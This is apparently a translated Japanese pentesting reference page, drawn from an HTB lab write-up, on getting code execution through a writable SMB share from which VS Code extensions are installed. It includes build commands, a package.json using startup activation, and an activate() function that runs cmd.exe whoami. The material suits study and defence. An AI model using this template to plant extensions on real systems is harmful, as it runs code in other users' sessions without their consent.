# <span class="translation-source-anchor" id="vs-code-extension-drop-share-execution"></span>VS Code 拡張機能のドロップ共有を介した実行

{{#include ../banners/hacktricks-training.md}}

VS Code 拡張機能と Visual Studio VSSDK 拡張機能は、どちらも `.vsix` 形式でパッケージ化されますが、マニフェストとランタイムは異なります。書き込み可能な SMB ドロップ共有が実行経路になるのは、別のユーザーまたはデプロイジョブがその共有上のパッケージを VS Code にインストールする場合 **だけです**。その後、拡張機能の `activate()` 関数が、そのユーザーの権限で拡張機能ホスト内で実行されます。`.vsix` を共有に書き込むだけでは実行されません。<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="package-and-activation-workflow"></span>パッケージ化とアクティベーションのワークフロー

まず、利用側の VS Code のバージョンと、共有上のパッケージが実際に同期またはインストールされることを確認します。TypeScript 拡張機能を生成し、意図する Node.js の処理を `activate()` に記述します。`onStartupFinished` のように、ユーザーがコマンドを選択しなくても動作するアクティベーションイベントを使用し、その後、拡張機能をコンパイルしてパッケージ化します。`engines.vscode` は **ランタイム互換性を判定する条件** です。`@types/vscode` を対象の API バージョンに合わせることはビルド時の互換性対策であり、インストール時の要件ではありません。<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
npx --package yo --package generator-code -- yo code
npm install --save-dev @types/vscode@^1.118.0
npm install -g @vscode/vsce
vsce package
code --install-extension ./example-0.0.1.vsix   # Test locally before delivery
```

VS Code 1.118 で動作するエディターでは、関連する `package.json` のフィールドは次のとおりです。<sup>[[1]](#references)[[2]](#references)</sup>

```json
{
  "activationEvents": ["onStartupFinished"],
  "engines": { "vscode": "^1.118.0" },
  "devDependencies": { "@types/vscode": "^1.118.0" }
}
```

最小限の `activate()` チェックでは、拡張機能ホストからコマンドを実行し、その出力をログに記録できます。テスト用の動作を置き換えるのは、想定するアカウントとセッションでパッケージが有効化されたことを確認してからにしてください。`onStartupFinished` イベントは起動後に発生するため、エディターが実際に起動し、拡張機能がインストールされて有効になっていなければ、コードが実行された証拠にはなりません。<sup>[[1]](#references)[[2]](#references)</sup>

```typescript
import { execFile } from 'node:child_process';
export function activate() {
  execFile('cmd.exe', ['/c', 'whoami'], (_err, stdout) => {
    console.log(stdout);
  });
}
export function deactivate() {}
```

ドロップ用共有への書き込み権限を持つ攻撃者は、テスト済みのパッケージをアップロードし、それを取り込むジョブを待つことができます。Checkpoint の例では、復元されたアカウントに共有への書き込み権限がありました。一方、最初に使用した低権限のアカウントには共有の読み取り権限しかありませんでした。この2つの前提条件を区別してください。**Visual Studio** の拡張機能については、この VS Code の手順ではなく、別の章である [Visual Studio VSIX 拡張機能の悪用](visual-studio-vsix-extension-abuse.md)を参照してください。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [2] [VS Code - アクティベーションイベント](https://code.visualstudio.com/api/references/activation-events)
- [3] [VS Code - 拡張機能の公開](https://code.visualstudio.com/api/working-with-extensions/publishing-extension)
